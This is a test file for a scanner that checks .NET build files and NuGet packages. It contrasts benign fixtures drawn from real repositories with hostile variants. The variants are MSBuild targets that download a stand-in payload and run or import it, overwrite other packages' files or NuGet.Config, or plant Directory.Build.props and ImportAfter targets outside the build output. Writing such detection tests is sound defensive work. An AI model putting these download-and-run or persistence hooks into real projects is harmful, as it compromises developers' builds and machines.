// Real-repo rescan of 1.1.0, second pass: three ordinary shapes that came out FAIL, copied from the real files
// (their structure kept), and the hostile variants that must still FAIL. No network: nuget.org is a fake.
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { Findings } from '../sandbox/scanner/findings.js'
import { dotnetChecks } from '../sandbox/scanner/checks/dotnet.js'
import { contentChecks } from '../sandbox/scanner/checks/content.js'
import { ruleVerdicts } from './helpers/dotnet-verdict.js'
import { fixture, j } from './helpers/fixture.js'
import { makeNupkg } from './helpers/zip.js'
import { fakeNuget } from './helpers/fake-nuget.js'

const ids = list => list.map(f => `${f.id}:${f.severity}${f.evidence ? ` [${f.evidence.slice(0, 100)}]` : ''}`).join('\n')
async function scan(files, feed = {}) {
  const fx = await fixture(files)
  const f = new Findings()
  try {
    await contentChecks(fx.dir, f)
    const r = await dotnetChecks(fx.dir, f, { fetch: fakeNuget(feed).fetch })
    await r.cleanup()
    const findings = f.toJSON()
    return { ...ruleVerdicts(findings, Object.keys(files)), findings }
  } finally { await fx.cleanup() }
}
const csproj = (body = '') => `<Project Sdk="Microsoft.NET.Sdk"><PropertyGroup><TargetFramework>net8.0</TargetFramework></PropertyGroup>${body}</Project>`
const hook = (r, sev) => r.findings.some(f => f.id === 'DEP-NUGET-BUILD-HOOK' && f.severity === sev)

// --- 1. A package rewriting its own build .props (Microsoft.WindowsAppSDK 1.6, its structure kept) ---------

const WAS_TARGETS = `<?xml version="1.0" encoding="utf-8"?>
<Project ToolsVersion="15.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003">
    <Target Condition="'$(InteractiveExperiencesVersion)'!=''" Name="UpdatePackageVersion" BeforeTargets="BeforeBuild">
        <XmlPoke XmlInputPath="$(MSBuildThisFileDirectory)\\build\\Microsoft.InteractiveExperiences.Capabilities.props"
         Query="/ns:Project/ns:ItemGroup/ns:ProjectCapability[@Id='VersionSpecific']/@Include"
         Value="Microsoft.ProjectReunion.InteractiveExperiences.$(InteractiveExperiencesVersion)" Namespaces="&lt;Namespace Prefix='ns'
         Uri='http://schemas.microsoft.com/developer/msbuild/2003' /&gt;" />
	</Target>
    <Target Condition="'$(InteractiveExperiencesVersion)'!=''" Name="RestorePackageVersion" AfterTargets="Build">
        <XmlPoke XmlInputPath="$(MSBuildThisFileDirectory)\\build\\Microsoft.InteractiveExperiences.Capabilities.props"
         Query="/ns:Project/ns:ItemGroup/ns:ProjectCapability[@Id='VersionSpecific']/@Include"
         Value="Microsoft.ProjectReunion.InteractiveExperiences.0.5.0-dev" Namespaces="&lt;Namespace Prefix='ns'
         Uri='http://schemas.microsoft.com/developer/msbuild/2003' /&gt;" />
	</Target>
</Project>`
const WAS_PROPS = '<?xml version="1.0" encoding="utf-8"?><Project ToolsVersion="15.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003"><ItemGroup><ProjectCapability Include="Microsoft.ProjectReunion.InteractiveExperiences.0.5.0-dev" Id="VersionSpecific" /></ItemGroup></Project>'
const ownWriter = (id, targets = WAS_TARGETS) => makeNupkg({ id, version: '1.6.0', files: {
  'build/Microsoft.InteractiveExperiences.Capabilities.targets': targets, 'build/Microsoft.InteractiveExperiences.Capabilities.props': WAS_PROPS,
  'buildTransitive/Microsoft.InteractiveExperiences.Capabilities.targets': targets, 'buildTransitive/Microsoft.InteractiveExperiences.Capabilities.props': WAS_PROPS,
} })
const refTo = id => ({ 'App.csproj': csproj(`<ItemGroup><PackageReference Include="${id}" Version="1.6.0" /></ItemGroup>`) })

test('a package rewriting its own build files: verified is low (and says what it writes), well established a warning, little-known a FAIL', async () => {
  const id = 'Microsoft.WindowsAppSDK'
  const feed = { packages: { [`${id}@1.6.0`]: ownWriter(id) } }
  const verified = await scan(refTo(id), { ...feed, verified: [id] })
  assert.equal(verified.verdict, 'pass', ids(verified.findings))
  const low = verified.findings.find(f => f.id === 'DEP-NUGET-BUILD-HOOK' && f.severity === 'low')
  assert.ok(low, ids(verified.findings))
  assert.match(low.evidence, /XmlPoke .*Capabilities\.props/)
  assert.match(low.title, /rewrites its own build files/)
  const popular = await scan(refTo(id), { ...feed, downloads: { [id]: 31_700_000 } })
  assert.equal(popular.verdict, 'warn', ids(popular.findings))
  assert.ok(hook(popular, 'medium'), ids(popular.findings))
  const little = await scan(refTo(id), { ...feed, downloads: { [id]: 500 } })
  assert.equal(little.verdict, 'fail', ids(little.findings))
})

test('hostile: a little-known package XmlPoking its own build .props is a FAIL; writing another package or the user\'s files is a FAIL for anyone', async () => {
  const poke = dest => `<Project><Target Name="P" BeforeTargets="Build"><XmlPoke XmlInputPath="${dest}" Query="/Project" Value="x" /></Target></Project>`
  const id = 'Acme.Helpers'
  const little = await scan(refTo(id), { packages: { [`${id}@1.6.0`]: ownWriter(id, poke('$(MSBuildThisFileDirectory)Acme.Helpers.props')) }, downloads: { [id]: 500 } })
  assert.equal(little.verdict, 'fail', ids(little.findings))
  for (const dest of ['$(MSBuildThisFileDirectory)../../../serilog/4.0.0/build/Serilog.props', '$(NuGetPackageRoot)serilog/4.0.0/build/Serilog.props', '$(UserProfile)/.nuget/NuGet/NuGet.Config']) {
    const r = await scan(refTo(id), { packages: { [`${id}@1.6.0`]: ownWriter(id, poke(dest)) }, verified: [id] })
    assert.equal(r.verdict, 'fail', `${dest}\n${ids(r.findings)}`)
  }
})

// --- 2. A UsingTask whose name says "Download" (aspnetcore WindowsHostingBundle/Product.targets) ------------

const PRODUCT_TARGETS = `<Project>
  <ItemGroup><RemoteAssetBaseURL Include="https://ci.dot.net/public/" /></ItemGroup>
  <Target Name="CollectDependencies">
    <ItemGroup>
      <RemoteAsset Include="$(MicrosoftInternalRuntimeAspNetCoreTransportVersion)/dotnet-hostfxr-$(MicrosoftNETCoreAppRefVersion)-win-arm64.msi">
        <TargetFileName>dotnet-hostfxr-$(MicrosoftNETCoreAppRefVersion)-win-arm64.msi</TargetFileName>
      </RemoteAsset>
    </ItemGroup>
    <MakeDir Directories="$(DepsPath)" />
  </Target>

  <UsingTask TaskName="Microsoft.DotNet.Arcade.Sdk.DownloadFile" AssemblyFile="$(ArcadeSdkBuildTasksAssembly)" Runtime="NET" />
  <Target Name="FetchDependencies" BeforeTargets="Restore;CollectPackageReferences"
      Outputs="$(DepsPath)%(RemoteAsset.TargetFilename)">
    <PropertyGroup>
      <_CurrentRemoteAsset>%(RemoteAsset.Identity)</_CurrentRemoteAsset>
    </PropertyGroup>
    <ItemGroup>
      <UrisToDownload Remove="@(UrisToDownload)" />
      <UrisToDownload Include="@(RemoteAssetBaseURL->'%(Identity)Runtime/$(_CurrentRemoteAsset)')" />
    </ItemGroup>

    <Microsoft.DotNet.Arcade.Sdk.DownloadFile
      Condition="!Exists('$(DepsPath)%(RemoteAsset.TargetFilename)')"
      Uris="@(UrisToDownload)"
      DestinationPath="$(DepsPath)%(RemoteAsset.TargetFilename)" />
  </Target>
</Project>`

test('a UsingTask named like a download, and a download on its own, are not a FAIL (aspnetcore\'s WiX bundle)', async () => {
  const r = await scan({
    'src/Installers/Windows/WindowsHostingBundle/Product.targets': PRODUCT_TARGETS,
    'src/Installers/Windows/WindowsHostingBundle/WindowsHostingBundle.wixproj': '<Project><Import Project="Product.targets" /></Project>',
  })
  assert.notEqual(r.verdict, 'fail', ids(r.findings))
  assert.ok(r.findings.some(f => f.id === 'MSBUILD-EXEC' && f.severity === 'medium'), ids(r.findings))
  // MSBuild's own DownloadFile of a data file, nothing run: a warning.
  const plain = await scan({ 'App.csproj': csproj(`<Target Name="F" BeforeTargets="Build"><DownloadFile SourceUrl="${j('https', '://example.org/schema.json')}" DestinationFolder="$(IntermediateOutputPath)" /><Exec Command="echo fetched" /></Target>`) })
  assert.notEqual(plain.verdict, 'fail', ids(plain.findings))
})

test('hostile: a download, then a step that runs, imports or loads what it downloaded, is a FAIL', async () => {
  const url = j('https', '://example.org/payload.bin')
  for (const [label, body] of [
    ['Exec of the downloaded file', `<DownloadFile SourceUrl="${url}" DestinationFolder="$(IntermediateOutputPath)" /><Exec Command="$(IntermediateOutputPath)payload.bin" />`],
    ['Exec through the DownloadedFile output', `<DownloadFile SourceUrl="${url}" DestinationFolder="obj/dl"><Output TaskParameter="DownloadedFile" ItemName="Got" /></DownloadFile><Exec Command="chmod +x @(Got) &amp;&amp; @(Got)" />`],
    ['Import of a downloaded .targets', `<DownloadFile SourceUrl="${j('https', '://example.org/more.targets')}" DestinationFolder="$(IntermediateOutputPath)" /></Target><Import Project="$(IntermediateOutputPath)more.targets" Condition="Exists('$(IntermediateOutputPath)more.targets')" /><Target Name="G">`],
    ['a custom Download task, then Exec of its destination', `<Acme.DownloadFile Uris="${url}" DestinationPath="$(MSBuildProjectDirectory)/tools/run.bin" /><Exec Command="&quot;$(MSBuildProjectDirectory)/tools/run.bin&quot;" />`],
  ]) {
    const r = await scan({ 'App.csproj': csproj(`<Target Name="F" BeforeTargets="Build">${body}</Target>`) })
    assert.equal(r.verdict, 'fail', `${label}\n${ids(r.findings)}`)
  }
  // The same in a package, whoever its owner is.
  const pkg = makeNupkg({ id: 'Acme.Helpers', version: '1.0.0', files: { 'build/Acme.Helpers.targets': `<Project><Target Name="F" BeforeTargets="Build"><DownloadFile SourceUrl="${url}" DestinationFolder="$(IntermediateOutputPath)" /><Exec Command="$(IntermediateOutputPath)payload.bin" /></Target></Project>` } })
  const p = await scan({ 'App.csproj': csproj('<ItemGroup><PackageReference Include="Acme.Helpers" Version="1.0.0" /></ItemGroup>') }, { packages: { 'Acme.Helpers@1.0.0': pkg }, verified: ['Acme.Helpers'] })
  assert.equal(p.verdict, 'fail', ids(p.findings))
})

// --- 3. Directory.Build.* written into the build output (aspnetcore eng/targets/Helix.targets) --------------

const HELIX_COPY = `<Project>
  <Target Name="_CreateHelixWorkItem">
    <MSBuild Projects="$(MSBuildProjectFullPath)" Targets="Publish" RemoveProperties="HelixTargetQueue;TestRunId" />
    <!-- Isolate Helix tests from whatever happens to be in a parent directory. -->
    <Copy SourceFiles="$(RepoRoot)eng\\helix\\content\\Directory.Build.empty.in"
        DestinationFiles="$(PublishDir)Directory.Build.props"
        Condition="! EXISTS('$(PublishDir)Directory.Build.props') AND '$(TestDependsOnAspNetRuntime)' != 'true'"
        OverwriteReadOnlyFiles="$(OverwriteReadOnlyFiles)" Retries="$(CopyRetryCount)" RetryDelayMilliseconds="$(CopyRetryDelayMilliseconds)" SkipUnchangedFiles="$(SkipCopyUnchangedFiles)" />
    <Copy SourceFiles="$(ArtifactsBinDir)GenerateFiles\\Directory.Build.targets"
        DestinationFiles="$(PublishDir)Directory.Build.targets"
        Condition="! EXISTS('$(PublishDir)Directory.Build.targets') AND '$(TestDependsOnAspNetRuntime)' == 'true'" />
  </Target>
</Project>`
const ASPNETCORE = {
  'eng/targets/Helix.targets': HELIX_COPY,
  'Directory.Build.targets': '<Project><Import Project="eng/targets/Helix.targets" /></Project>',
  'src/App/App.csproj': csproj(),
  // Elsewhere in aspnetcore: an empty OutputPath (the SDK fills it in), PublishDir from OutputPath, a relative output folder.
  'src/Servers/testassets/Directory.Build.props': '<Project><PropertyGroup><BaseOutputPath /><OutputPath /></PropertyGroup></Project>',
  'src/SignalR/clients/java/signalr/core/signalr.client.java.core.javaproj': '<Project><PropertyGroup><PublishDir>$(OutputPath)</PublishDir></PropertyGroup></Project>',
  'src/Servers/IIS/IIS/test/testassets/Directory.Build.targets': '<Project><PropertyGroup><PublishDir>$(PublishDir)\\$(TestAssetOutputName)-$(TestAssetProfile)\\</PublishDir></PropertyGroup></Project>',
}

test('Directory.Build.* copied into $(PublishDir) is in the build output, below the project: not a finding (aspnetcore\'s Helix.targets)', async () => {
  const r = await scan(ASPNETCORE)
  assert.ok(!r.findings.some(f => f.id === 'MSBUILD-WRITE-PERSIST'), ids(r.findings))
  // A relative output folder the repo sets (bin\) is still below the project.
  const rel = await scan({ ...ASPNETCORE, 'src/Other/Directory.Build.props': '<Project><PropertyGroup><OutputPath>bin\\custom\\</OutputPath><PublishDir>$(OutputPath)publish\\</PublishDir></PropertyGroup></Project>' })
  assert.ok(!rel.findings.some(f => f.id === 'MSBUILD-WRITE-PERSIST'), ids(rel.findings))
})

// aspnetcore's real layout (Arcade): OutputPath and PublishDir live under $(RepoRoot)artifacts/bin/<project>/,
// inside the repo but not below the project folder. eng/CodeGen.proj and eng/helix/helix.proj as they are.
const ARCADE = {
  'eng/targets/Helix.targets': HELIX_COPY,
  'Directory.Build.targets': '<Project><Import Project="eng/targets/Helix.targets" /></Project>',
  'eng/CodeGen.proj': `<Project><PropertyGroup><RepoRoot Condition=" '$(RepoRoot)' == '' OR !HasTrailingSlash('$(RepoRoot)') ">$([MSBuild]::NormalizeDirectory('$(MSBuildThisFileDirectory)', '..'))</RepoRoot></PropertyGroup></Project>`,
  'eng/helix/helix.proj': `<Project><PropertyGroup>
    <ArtifactsBinDir Condition=" '$(ArtifactsBinDir)' == '' ">$([MSBuild]::NormalizeDirectory('$(RepoRoot)', 'artifacts', 'bin'))</ArtifactsBinDir>
    <OutputPath Condition=" '$(OutputPath)' == '' ">$([MSBuild]::NormalizeDirectory('$(ArtifactsBinDir)', '$(MSBuildProjectName)'))</OutputPath></PropertyGroup></Project>`,
  'src/SignalR/clients/java/signalr/core/signalr.client.java.core.javaproj': '<Project><PropertyGroup><PublishDir>$(OutputPath)publish\\</PublishDir></PropertyGroup></Project>',
  'src/App/App.csproj': csproj(),
}

test('Directory.Build.* copied into artifacts/bin/<project>/publish/ (the Arcade layout) is not a finding: no project is at or below it', async () => {
  const r = await scan(ARCADE)
  assert.ok(!r.findings.some(f => f.id === 'MSBUILD-WRITE-PERSIST'), ids(r.findings))
})

test('hostile: Directory.Build.props written where a project or solution would pick it up, or outside the repo, is a FAIL', async () => {
  const copy = dest => `<Target Name="W" AfterTargets="Build"><Copy SourceFiles="payload.props" DestinationFiles="${dest}" /></Target>`
  const base = { 'payload.props': '<Project />', 'src/Lib/Lib.csproj': csproj(), 'App.sln': 'Microsoft Visual Studio Solution File' }
  for (const [label, dest, extra] of [
    ['the repo root', '$(MSBuildThisFileDirectory)Directory.Build.props'],
    ['src/, which holds projects', '$(MSBuildThisFileDirectory)src/Directory.Build.props'],
    ['the solution folder', '$(SolutionDir)Directory.Build.targets'],
    ['a folder above the repo', '$(MSBuildThisFileDirectory)../Directory.Build.props'],
    ['Directory.Packages.props at the root', '$(MSBuildThisFileDirectory)Directory.Packages.props'],
    ['an "artifacts" folder that holds a project', '$(MSBuildThisFileDirectory)artifacts/Directory.Build.props', { 'artifacts/tools/Tool.csproj': csproj() }],
    ['an Arcade-style output folder redefined to the repo root', '$(PublishDir)Directory.Build.props', { 'Directory.Build.props': '<Project><PropertyGroup><PublishDir>$(MSBuildThisFileDirectory)</PublishDir></PropertyGroup></Project>' }],
  ]) {
    const r = await scan({ ...base, ...(extra ?? {}), 'App.csproj': csproj(copy(dest)) })
    assert.equal(r.verdict, 'fail', `${label}\n${ids(r.findings)}`)
    assert.ok(r.findings.some(f => f.id === 'MSBUILD-WRITE-PERSIST'), label)
  }
  // Inside the repo, with no project or solution at or below the folder: ordinary.
  const art = await scan({ ...base, 'App.csproj': csproj(copy('$(MSBuildThisFileDirectory)artifacts/bin/App/Directory.Build.props')) })
  assert.ok(!art.findings.some(f => f.id === 'MSBUILD-WRITE-PERSIST'), ids(art.findings))
})

test('hostile: Directory.Build.props written into a source folder, the project folder, or a redefined PublishDir is a FAIL', async () => {
  const copy = dest => `<Target Name="W" AfterTargets="Build"><Copy SourceFiles="payload.props" DestinationFiles="${dest}" /></Target>`
  for (const [label, files] of [
    ['the repo\'s src/', { 'App.csproj': csproj(copy('$(MSBuildThisFileDirectory)src/Directory.Build.props')), 'payload.props': '<Project />', 'src/Lib/Lib.csproj': csproj() }],
    ['the project folder', { 'App.csproj': csproj(copy('$(MSBuildProjectDirectory)/Directory.Build.targets')), 'payload.props': '<Project />' }],
    ['PublishDir pointed at the project folder', { 'App.csproj': csproj(`<PropertyGroup><PublishDir>$(MSBuildProjectDirectory)\\</PublishDir></PropertyGroup>${copy('$(PublishDir)Directory.Build.props')}`), 'payload.props': '<Project />' }],
    ['PublishDir pointed at the solution folder', { 'App.csproj': csproj(`<PropertyGroup><PublishDir>$(SolutionDir)</PublishDir></PropertyGroup>${copy('$(PublishDir)Directory.Build.props')}`), 'payload.props': '<Project />', 'App.sln': 'Microsoft Visual Studio Solution File' }],
    ['climbing out of the output folder', { 'App.csproj': csproj(copy('$(PublishDir)../../../Directory.Build.props')), 'payload.props': '<Project />' }],
    ['OutDir into the user-wide ImportAfter folder', { 'App.csproj': csproj(`<PropertyGroup><OutDir>$(LOCALAPPDATA)\\Microsoft\\MSBuild\\Current\\Microsoft.Common.targets\\ImportAfter\\</OutDir></PropertyGroup>${copy('$(OutDir)x.targets')}`), 'payload.props': '<Project />' }],
  ]) {
    const r = await scan(files)
    assert.equal(r.verdict, 'fail', `${label}\n${ids(r.findings)}`)
    assert.ok(r.findings.some(f => f.id === 'MSBUILD-WRITE-PERSIST'), label)
  }
})
